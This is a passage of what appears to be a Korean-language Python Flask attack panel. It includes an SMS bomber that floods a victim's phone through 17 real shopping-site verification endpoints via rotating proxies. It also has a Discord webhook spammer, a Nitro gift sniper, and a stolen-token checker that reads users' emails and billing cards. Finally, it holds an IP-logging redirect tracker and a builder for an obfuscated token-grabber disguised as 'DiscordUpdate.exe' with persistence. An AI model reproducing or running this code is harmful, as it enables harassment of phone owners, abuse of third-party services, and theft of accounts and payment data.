  var res = await fetch('/api/webhook/start', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(data)
  });
  if (!res.ok) {
    var j = await res.json().catch(function(){ return { error: '?' }; });
    appendLog('wh', '[-] ' + j.error);
  }
  tick();
}

async function startNitro() {
  var data = {
    tokens: document.getElementById('nitro_tokens').value,
    channels: document.getElementById('nitro_channels').value,
    keyword: document.getElementById('nitro_keyword').value
  };
  var res = await fetch('/api/nitro/start', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(data)
  });
  if (!res.ok) {
    var j = await res.json().catch(function(){ return { error: '?' }; });
    appendLog('nitro', '[-] ' + j.error);
  }
  tick();
}

async function startTok() {
  var data = {
    tokens: document.getElementById('tok_list').value,
    billing: document.getElementById('tok_billing').checked
  };
  var res = await fetch('/api/token/start', {
    method: 'POST',
    headers: Object.assign({ 'Content-Type': 'application/json' }, bestAuth(['token'])),
    body: JSON.stringify(data)
  });
  if (res.status === 401) {
    localStorage.removeItem('tokenAuth');
    if (!isAdmin()) openPw('token', function(){ applyTab('token'); });
    return;
  }
  if (!res.ok) {
    var j = await res.json().catch(function(){ return { error: '?' }; });
    appendLog('tok', '[-] ' + j.error);
  }
  tick();
}

function buildGrabber() {
  var wh = document.getElementById('gb_wh').value.trim();
  var name = (document.getElementById('gb_name').value.trim() || 'DiscordUpdate').replace(/\\.exe$/i, '');
  var persist = document.getElementById('gb_persist').checked;
  var selfdel = document.getElementById('gb_selfdel').checked;
  var st = document.getElementById('gb_status');
  if (wh.indexOf('https://discord.com/api/webhooks/') !== 0) {
    st.style.color = '#ff1f3d';
    st.textContent = '[-] 주소 형식이 잘못됐어';
    return;
  }
  var key = 1 + Math.floor(Math.random() * 255);
  var enc = new TextEncoder().encode(wh);
  var bytes = [];
  for (var i = 0; i < enc.length; i++) bytes.push('0x' + (enc[i] ^ key).toString(16).padStart(2, '0').toUpperCase());
  var src = document.getElementById('gb_tpl').value;
  src = src.split('__WEBHOOK_BYTES__').join(bytes.join(', '));
  src = src.split('__KEY__').join('0x' + key.toString(16).padStart(2, '0').toUpperCase());
  var defines = '';
  if (persist) defines += '#define PERSIST 1\\n';
  if (selfdel) defines += '#define SELFDELETE 1\\n';
  src = defines + src;
  var blob = new Blob([src], { type: 'text/plain' });
  var a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = 'grabber.cpp';
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  st.style.color = '#22c55e';
  st.textContent = '[+] grabber.cpp 다운로드 완료. 깃허브에 올려.';
  appendLog('gb', '[+] grabber.cpp 생성됨 (' + name + '.exe로 이름 바꿔)');
}

async function ipCreate() {
  var data = {
    target: document.getElementById('ip_target').value,
    webhook: document.getElementById('ip_webhook').value
  };
  var res = await fetch('/api/iplog/create', {
    method: 'POST',
    headers: Object.assign({ 'Content-Type': 'application/json' }, bestAuth(['admin'])),
    body: JSON.stringify(data)
  });
  if (res.status === 401) {
    localStorage.removeItem('adminAuth');
    openPw('admin', function(){ applyTab('iplog'); });
    return;
  }
  if (!res.ok) {
    var j = await res.json().catch(function(){ return { error: '?' }; });
    document.getElementById('ip_result').innerHTML = '<span style="color:#ff1f3d">[-] ' + j.error + '</span>';
    return;
  }
  var j = await res.json();
  document.getElementById('ip_result').innerHTML =
    '<span style="color:#22c55e">[+] 생성됨</span><br>' +
    '<span id="ip_copy_btn" style="color:#ff1f3d;cursor:pointer;word-break:break-all">' + j.short_url + '</span><br>' +
    '<span style="color:#6b3540;font-size:10px">탭하면 복사됨</span>';
  var cbtn = document.getElementById('ip_copy_btn');
  if (cbtn) {
    cbtn.onclick = function() {
      navigator.clipboard.writeText(j.short_url);
      cbtn.textContent = '복사됨!';
    };
  }
  tick();
}

async function ipDelete(code) {
  await fetch('/api/iplog/delete', {
    method: 'POST',
    headers: Object.assign({ 'Content-Type': 'application/json' }, bestAuth(['admin'])),
    body: JSON.stringify({ code: code })
  });
  tick();
}

function loadAdmin() {
  if (!localStorage.getItem('adminAuth')) {
    document.getElementById('adm_badge').classList.add('hidden');
    document.getElementById('adm_token').textContent = '-';
    document.getElementById('adm_text').textContent = '-';
    document.getElementById('adm_rotate').textContent = '-';
    openPw('admin', function(){ applyTab('admin'); });
    return;
  }
  tick();
}

function logoutAdmin() {
  localStorage.removeItem('adminAuth');
  localStorage.removeItem('tokenAuth');
  localStorage.removeItem('textAuth');
  document.getElementById('adm_badge').classList.add('hidden');
  document.getElementById('adm_token').textContent = '-';
  document.getElementById('adm_text').textContent = '-';
  document.getElementById('adm_rotate').textContent = '-';
  applyTab('sms');
}

document.addEventListener('DOMContentLoaded', function() {
  tick();
  setInterval(tick, 2000);
});
</script>
</body>
</html>
"""


def _get_loop():
    with LOCK:
        loop = STATE.get("_loop")
        if loop is None or loop.is_closed():
            loop = asyncio.new_event_loop()
            STATE["_loop"] = loop
            t = threading.Thread(target=_run_loop, args=(loop,), daemon=True)
            t.start()
        return loop


def _run_loop(loop):
    asyncio.set_event_loop(loop)
    try:
        loop.run_forever()
    except Exception:
        pass


def split_phone(phone):
    clean = re.sub(r"[^0-9]", "", phone or "")
    if len(clean) == 11:
        p1, p2, p3 = clean[:3], clean[3:7], clean[7:]
    elif len(clean) == 10:
        p1, p2, p3 = clean[:3], clean[3:6], clean[6:]
    else:
        raise ValueError("10~11자리 숫자만")
    return {"plain": clean, "dashed": f"{p1}-{p2}-{p3}", "p1": p1, "p2": p2, "p3": p3}


ENDPOINTS = [
    {"name": "shopma", "url": "https://www.shopma.net/memjoin/epwsend.asp", "method": "POST", "type": "form", "payload": lambda p: {"phone": p["dashed"], "mobEm": "0", "cjumin1": "2011-01-01", "cname": "", "gub": "pe"}, "success": lambda r, t: r == 200},
    {"name": "idus", "url": "https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication", "method": "POST", "type": "json", "payload": lambda p: {"cellphone": p["dashed"], "from_seller": "0", "only_auth": "1", "platform": "web"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.idus.com", "Referer": "https://www.idus.com/"}},
    {"name": "wivismall", "url": "https://www.wivismall.com/customer/certno/send", "method": "POST", "type": "json", "payload": lambda p: {"cellPhnno": p["dashed"], "certnoSendGb": "JOIN", "certType": "MOBILE"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wivismall.com", "Referer": "https://www.wivismall.com/"}},
    {"name": "uglyus", "url": "https://api.uglyus.co.kr/users/send-validation", "method": "POST", "type": "json", "payload": lambda p: {"phone": p["plain"]}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://uglyus.co.kr", "Referer": "https://uglyus.co.kr/"}},
    {"name": "boribori", "url": "https://apix.boribori.co.kr/member/auth/nonMem", "method": "POST", "type": "json", "payload": lambda p: {"phone": p["dashed"], "siteCd": "2", "countryCd": "001", "langCd": "001", "deviceCd": "001", "mandM": "b_bori_pc_seo"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.boribori.co.kr", "Referer": "https://www.boribori.co.kr/"}},
    {"name": "frip", "url": "https://identity.frip.co.kr/validation/phone/request", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p["plain"]}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://www.frip.co.kr", "Referer": "https://www.frip.co.kr/"}},
    {"name": "mimi", "url": "https://www.miminemarket.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "6", "sc_htel1": p["p1"], "sc_htel2": p["p2"], "sc_htel3": p["p3"]}, "success": lambda r, t: r == 200 and '"result":"ok"' in t},
    {"name": "8dogam", "url": "https://api.8dogam.com/web/verifications/sms", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.8dogam.com", "Referer": "https://www.8dogam.com/"}},
    {"name": "noble", "url": "https://www.nnoble.co.kr/html/_include/send_sms.php", "method": "POST", "type": "form", "payload": lambda p: {"phone": p["dashed"], "type": "join"}, "success": lambda r, t: r == 200},
    {"name": "giftishow", "url": lambda p: f"https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.giftishow.co.kr/", "Origin": "https://www.giftishow.co.kr"}},
    {"name": "wingeat", "url": "https://api.wingeat.com/api/auth/sms/send", "method": "POST", "type": "json", "payload": lambda p: {"phone": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wingeat.com", "Referer": "https://www.wingeat.com/"}},
    {"name": "oasis", "url": lambda p: f"https://www.oasis.co.kr/join/sendOtp/{p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200},
    {"name": "motnany", "url": "https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.motnany.com", "Referer": "https://www.motnany.com/"}},
    {"name": "fruitsfamily", "url": "https://web-server.production.fruitsfamily.com/graphql", "method": "POST", "type": "json", "payload": lambda p: {"operationName": "requestIdentificationV2", "query": "query requestIdentificationV2($phone: String!) {\n requestIdentificationV2(phone: $phone)\n}", "variables": {"phone": p["plain"]}}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.fruitsfamily.com", "Referer": "https://www.fruitsfamily.com/"}},
    {"name": "lookpin", "url": "https://api.lookpin.co.kr/api/v3/sms-auth", "method": "POST", "type": "json", "payload": lambda p: {"phone_number": p["plain"], "app_hash": None, "country_code": None}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.lookpin.co.kr", "Referer": "https://www.lookpin.co.kr/", "lookpin-app-version": "2.18.18", "lookpin-platform": "Web-Renewal"}},
    {"name": "goobneshop", "url": "https://api.goobneshop.co.kr/api/public/phone/auth/member/send", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.goobneshop.co.kr", "Referer": "https://www.goobneshop.co.kr/"}},
    {"name": "kurly", "url": "https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p["plain"]}, "success": lambda r, t: r in (200, 204), "headers": {"Origin": "https://www.kurly.com"}},
]


async def _sms_worker(run_id, phone, proxies, active_endpoints, threads, delay_ms, max_seconds):
    p = split_phone(phone)
    delay = delay_ms / 1000.0
    sem = asyncio.Semaphore(threads)
    connector = aiohttp.TCPConnector(limit=threads * 2, ssl=False, force_close=False)
    timeout = aiohttp.ClientTimeout(total=4, connect=3)
    start = time.monotonic()

    def alive():
        return STATE["sms_running"] and STATE["sms_run_id"] == run_id

    try:
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            async def send_one():
                if not alive():
                    return
                async with sem:
                    if not alive():
                        return
                    proxy_raw = random.choice(proxies)
                    proxy = proxy_raw if "://" in proxy_raw else f"http://{proxy_raw}"
                    ep = random.choice(active_endpoints)
                    try:
                        headers = {"User-Agent": "Mozilla/5.0", "Accept": "application/json, text/plain, */*"}
                        headers.update(ep.get("headers") or {})
                        url = ep["url"](p) if callable(ep["url"]) else ep["url"]
                        payload = ep["payload"](p)
                        req_type = ep.get("type", "json")
                        kwargs = {}
                        if ep["method"] == "GET":
                            if req_type in ("json", "form"):
                                kwargs["params"] = payload
                        else:
                            if req_type == "json":
                                kwargs["json"] = payload
                                headers["Content-Type"] = "application/json"
                            elif req_type == "form":
                                kwargs["data"] = urlencode(payload)
                                headers["Content-Type"] = "application/x-www-form-urlencoded"
                        if ep["method"] == "GET":
                            async with session.get(url, headers=headers, proxy=proxy, **kwargs) as r:
                                status, text = r.status, (await r.read()).decode("utf-8", "ignore")
                        else:
                            async with session.post(url, headers=headers, proxy=proxy, **kwargs) as r:
                                status, text = r.status, (await r.read()).decode("utf-8", "ignore")
                        if ep["success"](status, text):
                            with LOCK:
                                STATE["sms_sent"] += 1
                            _log("sms", f"[+] {ep['name']} {status}")
                        else:
                            with LOCK:
                                STATE["sms_fail"] += 1
                            if status in (403, 429):
                                _log("sms", f"[-] {ep['name']} 밴 {status}")
                    except asyncio.CancelledError:
                        raise
                    except Exception:
                        with LOCK:
                            STATE["sms_fail"] += 1
                    finally:
                        if delay > 0:
                            try:
                                await asyncio.sleep(delay)
                            except asyncio.CancelledError:
                                pass
            pending = set()
            while alive():
                if max_seconds > 0 and (time.monotonic() - start) >= max_seconds:
                    hrs = max_seconds / 3600.0
                    _log("sms", f"[*] 설정 시간({hrs:g}시간) 지남 — 자동 종료")
                    with LOCK:
                        if STATE["sms_run_id"] == run_id:
                            STATE["sms_running"] = False
                            STATE["sms_run_id"] = ""
                    break
                pending = {t for t in pending if not t.done()}
                while len(pending) < threads and alive():
                    pending.add(asyncio.create_task(send_one()))
                await asyncio.sleep(0.01)
            for t in pending:
                t.cancel()
            if pending:
                await asyncio.gather(*pending, return_exceptions=True)
    finally:
        with LOCK:
            if STATE["sms_run_id"] == run_id:
                STATE["sms_running"] = False
                STATE["sms_run_id"] = ""


async def _wh_worker(urls, messages, count, delay_ms, embed, threads):
    delay = delay_ms / 1000.0
    sem = asyncio.Semaphore(threads)
    connector = aiohttp.TCPConnector(limit=threads * 2, ssl=False)
    timeout = aiohttp.ClientTimeout(total=8, connect=5)
    try:
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            async def send_one(url):
                if not STATE["wh_running"]:
                    return
                async with sem:
                    if not STATE["wh_running"]:
                        return
                    msg = random.choice(messages)
                    payload = {}
                    if embed:
                        payload["embeds"] = [{"description": msg, "color": 0xff1f3d}]
                    else:
                        payload["content"] = msg
                    tag = url[-10:]
                    try:
                        async with session.post(url, json=payload) as r:
                            if r.status in (200, 204):
                                with LOCK:
                                    STATE["wh_sent"] += 1
                                _log("wh", f"[+] {tag}")
                            elif r.status == 429:
                                try:
                                    wait = float((await r.json()).get("retry_after", 1.0))
                                except Exception:
                                    wait = 1.0
                                _log("wh", f"[!] {tag} 429 {wait:.1f}s")
                                await asyncio.sleep(wait)
                            else:
                                with LOCK:
                                    STATE["wh_fail"] += 1
                                _log("wh", f"[-] {tag} {r.status}")
                    except asyncio.CancelledError:
                        raise
                    except Exception as e:
                        with LOCK:
                            STATE["wh_fail"] += 1
                        _log("wh", f"[-] {tag} {type(e).__name__}")
                    finally:
                        if delay > 0:
                            try:
                                await asyncio.sleep(delay)
                            except asyncio.CancelledError:
                                pass
            pending = set()
            total = len(urls) * count
            while STATE["wh_running"]:
                pending = {t for t in pending if not t.done()}
                while len(pending) < threads and STATE["wh_running"]:
                    pending.add(asyncio.create_task(send_one(random.choice(urls))))
                with LOCK:
                    done = STATE["wh_sent"] + STATE["wh_fail"]
                if done >= total:
                    break
                await asyncio.sleep(0.05)
            for t in pending:
                t.cancel()
            if pending:
                await asyncio.gather(*pending, return_exceptions=True)
    finally:
        STATE["wh_running"] = False


async def _nitro_worker(tokens, channels, keyword):
    connector = aiohttp.TCPConnector(limit=100, ssl=False)
    timeout = aiohttp.ClientTimeout(total=10, connect=6)
    seen = set()
    last_ids = {}
    try:
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            async def poll(token, channel):
                headers = {"Authorization": token, "User-Agent": "Mozilla/5.0"}
                key = (token[:12], channel)
                tg = token[-4:]
                while STATE["nitro_running"]:
                    url = f"https://discord.com/api/v9/channels/{channel}/messages?limit=20"
                    after = last_ids.get(key)
                    if after:
                        url += f"&after={after}"
                    try:
                        async with session.get(url, headers=headers) as r:
                            if r.status == 200:
                                for m in await r.json():
                                    if m["id"] in seen:
                                        continue
                                    seen.add(m["id"])
                                    if len(seen) > 5000:
                                        seen.clear()
                                    cur = last_ids.get(key, "0")
                                    if int(m["id"]) > int(cur):
                                        last_ids[key] = m["id"]
                                    content = m.get("content") or ""
                                    hit = None
                                    if keyword:
                                        try:
                                            mm = re.search(keyword, content)
                                            if mm:
                                                hit = ("kw", mm.group(0))
                                        except re.error:
                                            if keyword.lower() in content.lower():
                                                hit = ("kw", keyword)
                                    else:
                                        mm = re.search(r"(?:discord\.gift/|discord\.com/gifts/|discordapp\.com/gifts/)([A-Za-z0-9_-]{16,24})", content)
                                        if mm:
                                            hit = ("nitro", mm.group(1))
                                    if not hit:
                                        continue
                                    _log("nitro", f"[!] [{tg}] {hit[0]} {hit[1]}")
                                    if hit[0] == "nitro":
                                        claim = f"https://discord.com/api/v9/entitlements/gift-codes/{hit[1]}/redeem"
                                        try:
                                            async with session.post(claim, headers=headers, json={}) as cr:
                                                if cr.status == 200:
                                                    _log("nitro", f"[+] CLAIMED {hit[1]}")
                                                else:
                                                    _log("nitro", f"[-] {hit[1]} {cr.status}")
                                        except Exception:
                                            pass
                            elif r.status in (401, 403):
                                _log("nitro", f"[-] [{tg}] 토큰무효 {r.status}")
                                return
                            elif r.status == 429:
                                try:
                                    w = float((await r.json()).get("retry_after", 2.0))
                                except Exception:
                                    w = 2.0
                                await asyncio.sleep(w)
                                continue
                    except asyncio.CancelledError:
                        raise
                    except Exception:
                        pass
                    try:
                        await asyncio.sleep(2)
                    except asyncio.CancelledError:
                        break
            pending = set()
            for t in tokens:
                for ch in channels:
                    pending.add(asyncio.create_task(poll(t, ch)))
            if pending:
                await asyncio.gather(*pending, return_exceptions=True)
    finally:
        STATE["nitro_running"] = False


async def _tok_worker(tokens, billing):
    connector = aiohttp.TCPConnector(limit=20, ssl=False)
    timeout = aiohttp.ClientTimeout(total=10, connect=5)
    try:
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            async def check(t):
                if not STATE["tok_running"]:
                    return
                headers = {"Authorization": t, "User-Agent": "Mozilla/5.0"}
                short = t[:20]
                try:
                    async with session.get("https://discord.com/api/v9/users/@me", headers=headers) as r:
                        if r.status == 200:
                            u = await r.json()
                            line = f"[+] {u.get('username')}#{u.get('discriminator','0')} | id:{u.get('id')} | {u.get('email','?')}"
                            if billing:
                                try:
                                    async with session.get("https://discord.com/api/v9/users/@me/billing/payment-sources", headers=headers) as br:
                                        if br.status == 200:
                                            ps = await br.json()
                                            line += f" | cards:{len(ps)}"
                                except Exception:
                                    pass
                            with LOCK:
                                STATE["tok_valid"] += 1
                            _log("tok", line)
                        else:
                            with LOCK:
                                STATE["tok_invalid"] += 1
                            _log("tok", f"[-] {short}... ({r.status})")
                except Exception as e:
                    with LOCK:
                        STATE["tok_invalid"] += 1
                    _log("tok", f"[-] {short}... {type(e).__name__}")
            await asyncio.gather(*[check(t) for t in tokens], return_exceptions=True)
    finally:
        STATE["tok_running"] = False


async def _process_ip_hit(hit, code, webhook_url):
    ip = hit["ip"]
    city, country, isp = "", "", ""
    if not ip.startswith(("10.", "127.", "192.168.", "172.16.", "172.17.", "172.18.", "172.19.", "172.2", "172.30.", "172.31.")):
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                async with s.get(f"https://ipapi.co/{ip}/json/", headers={"User-Agent": "Toolkit/1.0"}) as r:
                    if r.status == 200:
                        j = await r.json()
                        city = j.get("city") or ""
                        country = j.get("country_name") or ""
                        isp = j.get("org") or ""
        except Exception:
            pass
    with LOCK:
        hit["city"] = city
        hit["country"] = country
        hit["isp"] = isp
    loc = f"{city}, {country}".strip(", ") if (city or country) else "?"
    if loc != "?":
        _log("ip", f"[~] {code} → {loc}")
    if webhook_url:
        try:
            embed = {
                "title": f"IP hit: /go/{code}",
                "color": 0xff1f3d,
                "fields": [
                    {"name": "IP", "value": f"`{ip}`", "inline": True},
                    {"name": "위치", "value": loc, "inline": True},
                    {"name": "ISP", "value": isp or "?", "inline": True},
                    {"name": "Referer", "value": hit["ref"][:200] or "-", "inline": False},
                    {"name": "User-Agent", "value": hit["ua"][:300] or "-", "inline": False},
                ],
            }
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                await s.post(webhook_url, json={"embeds": [embed]})
        except Exception:
            pass


@app.route("/")
def index():
    return Response(HTML, content_type="text/html; charset=utf-8")


@app.route("/api/health")
def health():
    return jsonify({"ok": True, "links": len(STATE["ip_links"]), "hits": STATE["ip_hits_total"],
                    "running": _any_running()})


@app.route("/api/all/status")
def all_status():
    try:
        s_sms = int(request.args.get("since_sms", 0))
        s_wh = int(request.args.get("since_wh", 0))
        s_nitro = int(request.args.get("since_nitro", 0))
        s_tok = int(request.args.get("since_tok", 0))
        s_ip = int(request.args.get("since_ip", 0))
    except ValueError:
        s_sms = s_wh = s_nitro = s_tok = s_ip = 0

    sms_logs, sms_seq = _logs_since("sms", s_sms)
    wh_logs, wh_seq = _logs_since("wh", s_wh)
    nitro_logs, nitro_seq = _logs_since("nitro", s_nitro)
    tok_logs, tok_seq = _logs_since("tok", s_tok)
    ip_logs, ip_seq = _logs_since("ip", s_ip)

    with LOCK:
        started = STATE.get("sms_started_at")
        mx = STATE.get("sms_max_seconds", 0)
        sms_running = STATE["sms_running"]
        remaining = None
        if sms_running and started and mx > 0:
            remaining = max(0, int(mx - (time.monotonic() - started)))
        links = [
            {"code": c, "target": v["target"][:120], "hits": v["hits"], "webhook": bool(v.get("webhook"))}
            for c, v in STATE["ip_links"].items()
        ]
        payload = {
            "sms": {"running": sms_running, "sent": STATE["sms_sent"], "fail": STATE["sms_fail"],
                    "remaining": remaining, "logs": sms_logs, "seq": sms_seq},
            "wh": {"running": STATE["wh_running"], "sent": STATE["wh_sent"], "fail": STATE["wh_fail"],
                   "logs": wh_logs, "seq": wh_seq},
            "nitro": {"running": STATE["nitro_running"], "logs": nitro_logs, "seq": nitro_seq},
            "tok": {"running": STATE["tok_running"], "valid": STATE["tok_valid"],
                    "invalid": STATE["tok_invalid"], "logs": tok_logs, "seq": tok_seq},
            "ip": {"total": STATE["ip_hits_total"], "logs": ip_logs, "seq": ip_seq, "links": links},
        }

    if check_auth("admin"):
        payload["admin"] = {
            "token": rotating_password("token"),
            "text": rotating_password("text"),
            "next_rotate_in": int(next_rotate_seconds()),
        }
    return jsonify(payload)


@app.route("/go/<code>")
def go_redirect(code):
    with LOCK:
        link = STATE["ip_links"].get(code)
        if not link:
            return Response("<h1>404</h1><p>link not found</p>", content_type="text/html; charset=utf-8", status=404)
        link_copy = dict(link)
    xff = request.headers.get("X-Forwarded-For", "")
    ip = (xff.split(",")[0].strip() if xff else "") or (request.remote_addr or "?")
    ua = (request.headers.get("User-Agent") or "")[:300]
    ref = (request.headers.get("Referer") or "")[:300]
    hit = {"code": code, "ip": ip, "ua": ua, "ref": ref, "time": time.time(), "city": "", "country": "", "isp": ""}
    with LOCK:
        STATE["ip_hits"].append(hit)
        STATE["ip_hits_total"] += 1
        if len(STATE["ip_hits"]) > 2000:
            STATE["ip_hits"] = STATE["ip_hits"][-2000:]
        if code in STATE["ip_links"]:
            STATE["ip_links"][code]["hits"] += 1
    _log("ip", f"[+] {code} | {ip} | {ua[:60] or '-'}")
    wh = link_copy.get("webhook", "")
    try:
        asyncio.run_coroutine_threadsafe(_process_ip_hit(hit, code, wh), _get_loop())
    except Exception:
        pass
    return redirect(link_copy["target"], code=302)


@app.route("/api/auth/login", methods=["POST"])
def auth_login():
    data = request.get_json(silent=True) or {}
    pw = (data.get("password") or "").strip()
    scope = (data.get("scope") or "").strip()
    if scope not in ("admin", "token", "text"):
        return jsonify({"ok": False, "error": "잘못된 요청"}), 400
    ok = (pw == ADMIN_PASSWORD) if scope == "admin" else (pw == rotating_password(scope))
    if not ok:
        return jsonify({"ok": False, "error": "비밀번호 틀림"}), 401
    return jsonify({"ok": True, "session": issue_session(scope)})


@app.route("/api/admin/passwords")
def admin_passwords():
    if not check_auth("admin"):
        return jsonify({"error": "권한 없음"}), 401
    return jsonify({
        "token": rotating_password("token"),
        "text": rotating_password("text"),
        "next_rotate_in": int(next_rotate_seconds()),
    })


@app.route("/api/iplog/create", methods=["POST"])
def iplog_create():
    if not check_auth("admin"):
        return jsonify({"error": "인증 필요"}), 401
    data = request.get_json(silent=True) or {}
    target = (data.get("target") or "").strip()
    webhook = (data.get("webhook") or "").strip()
    if not target.startswith(("http://", "https://")):
        return jsonify({"error": "URL은 http(s)://로 시작해야 함"}), 400
    if webhook and not webhook.startswith("https://discord.com/api/webhooks/"):
        return jsonify({"error": "웹훅 URL 형식 틀림"}), 400
    code = secrets.token_urlsafe(6)[:8]
    with LOCK:
        while code in STATE["ip_links"]:
            code = secrets.token_urlsafe(6)[:8]
        STATE["ip_links"][code] = {"target": target, "webhook": webhook, "created": time.time(), "hits": 0}
    short = request.host_url.rstrip("/") + "/go/" + code
    return jsonify({"code": code, "short_url": short})


@app.route("/api/iplog/delete", methods=["POST"])
def iplog_delete():
    if not check_auth("admin"):
        return jsonify({"error": "인증 필요"}), 401
    data = request.get_json(silent=True) or {}
    with LOCK:
        STATE["ip_links"].pop((data.get("code") or "").strip(), None)
    return jsonify({"ok": True})


@app.route("/api/sms/start", methods=["POST"])
def sms_start():
    if not check_auth("text"):
        return jsonify({"error": "인증 필요"}), 401
    if STATE["sms_running"]:
        return jsonify({"error": "이미 실행중"}), 400
    data = request.get_json(silent=True) or {}
    proxies = [p.strip() for p in (data.get("proxies") or "").splitlines() if p.strip()]
    if not proxies:
        return jsonify({"error": "프록시 없음"}), 400
    skip_raw = (data.get("skip") or "").strip()
    skip = {s.strip().lower() for s in re.split(r"[,，\s]+", skip_raw) if s.strip()}
    active = [e for e in ENDPOINTS if e["name"].lower() not in skip]
    if not active:
        return jsonify({"error": "제외 후 엔드포인트 0개"}), 400
    try:
        phone = (data.get("phone") or "").strip()
        split_phone(phone)
        threads = max(1, min(int(data.get("threads", 150)), 500))
        delay_ms = max(0, int(data.get("delay", 50)))
        hours = max(0.0, min(float(data.get("hours", DEFAULT_RUN_HOURS)), 720.0))
        max_seconds = int(hours * 3600)
    except (ValueError, TypeError) as e:
        return jsonify({"error": str(e)}), 400
    run_id = secrets.token_hex(8)
    with LOCK:
        STATE["sms_running"] = True
        STATE["sms_run_id"] = run_id
        STATE["sms_started_at"] = time.monotonic()
        STATE["sms_max_seconds"] = max_seconds
        STATE["sms_sent"] = 0
        STATE["sms_fail"] = 0
        STATE["sms_logs"] = []
    label = "무제한" if max_seconds == 0 else f"{hours:g}시간"
    _log("sms", f"[*] 시작 — 활성 {len(active)}개 / 제외 {len(skip)}개 / {label}")
    _ensure_keepalive()
    asyncio.run_coroutine_threadsafe(
        _sms_worker(run_id, phone, proxies, active, threads, delay_ms, max_seconds), _get_loop()
    )
    return jsonify({"status": "started"})


@app.route("/api/sms/stop", methods=["POST"])
def sms_stop():
    if not check_any_auth():
        return jsonify({"error": "인증 필요"}), 401
    with LOCK:
        STATE["sms_running"] = False
        STATE["sms_run_id"] = ""
    _log("sms", "[*] 중지")
    return jsonify({"status": "stopped"})


@app.route("/api/webhook/start", methods=["POST"])
def wh_start():
    if STATE["wh_running"]:
        return jsonify({"error": "이미 실행중"}), 400
    data = request.get_json(silent=True) or {}
    urls = [u.strip() for u in (data.get("urls") or "").splitlines() if u.strip()]
    urls = [u for u in urls if u.startswith("https://discord.com/api/webhooks/")]
    if not urls:
        return jsonify({"error": "유효한 URL 없음"}), 400
    messages = [m.strip() for m in (data.get("msgs") or "").splitlines() if m.strip()] or ["6767"]
    try:
        count = max(1, min(int(data.get("count", 10)), 1000))
        threads = max(1, min(int(data.get("threads", 10)), 100))
    except (ValueError, TypeError) as e:
        return jsonify({"error": str(e)}), 400
    embed = bool(data.get("embed", False))
    with LOCK:
        STATE["wh_running"] = True
        STATE["wh_sent"] = 0
        STATE["wh_fail"] = 0
        STATE["wh_logs"] = []
    _log("wh", f"[*] 시작 — URL {len(urls)} × {count}")
    _ensure_keepalive()
    asyncio.run_coroutine_threadsafe(_wh_worker(urls, messages, count, 200, embed, threads), _get_loop())
    return jsonify({"status": "started"})


@app.route("/api/webhook/stop", methods=["POST"])
def wh_stop():
    STATE["wh_running"] = False
    _log("wh", "[*] 중지")
    return jsonify({"status": "stopped"})


@app.route("/api/nitro/start", methods=["POST"])
def nitro_start():
    if STATE["nitro_running"]:
        return jsonify({"error": "이미 실행중"}), 400
    data = request.get_json(silent=True) or {}
    tokens = []
    for t in (data.get("tokens") or "").splitlines():
        t = t.strip()
        if t.lower().startswith("bearer "):
            t = t[7:].strip()
        if t and len(t) >= 20:
            tokens.append(t)
    if not tokens:
        return jsonify({"error": "유효한 토큰 없음"}), 400
    channels = [c.strip() for c in (data.get("channels") or "").splitlines() if c.strip()]
    channels = [c for c in channels if c.isdigit()]
    if not channels:
        return jsonify({"error": "유효한 채널ID 없음"}), 400
    keyword = (data.get("keyword") or "").strip()
    with LOCK:
        STATE["nitro_running"] = True
        STATE["nitro_logs"] = []
    _log("nitro", f"[*] 가동 — {len(tokens)} tok × {len(channels)} ch")
    _ensure_keepalive()
    asyncio.run_coroutine_threadsafe(_nitro_worker(tokens, channels, keyword), _get_loop())
    return jsonify({"status": "started"})


@app.route("/api/nitro/stop", methods=["POST"])
def nitro_stop():
    STATE["nitro_running"] = False
    _log("nitro", "[*] 중지")
    return jsonify({"status": "stopped"})


@app.route("/api/token/start", methods=["POST"])
def tok_start():
    if not check_auth("token"):
        return jsonify({"error": "인증 필요"}), 401
    if STATE["tok_running"]:
        return jsonify({"error": "이미 실행중"}), 400
    data = request.get_json(silent=True) or {}
    tokens = []
    for t in (data.get("tokens") or "").splitlines():
        t = t.strip()
        if t.lower().startswith("bearer "):
            t = t[7:].strip()
        if t:
            tokens.append(t)
    if not tokens:
        return jsonify({"error": "토큰 없음"}), 400
    billing = bool(data.get("billing", False))
    with LOCK:
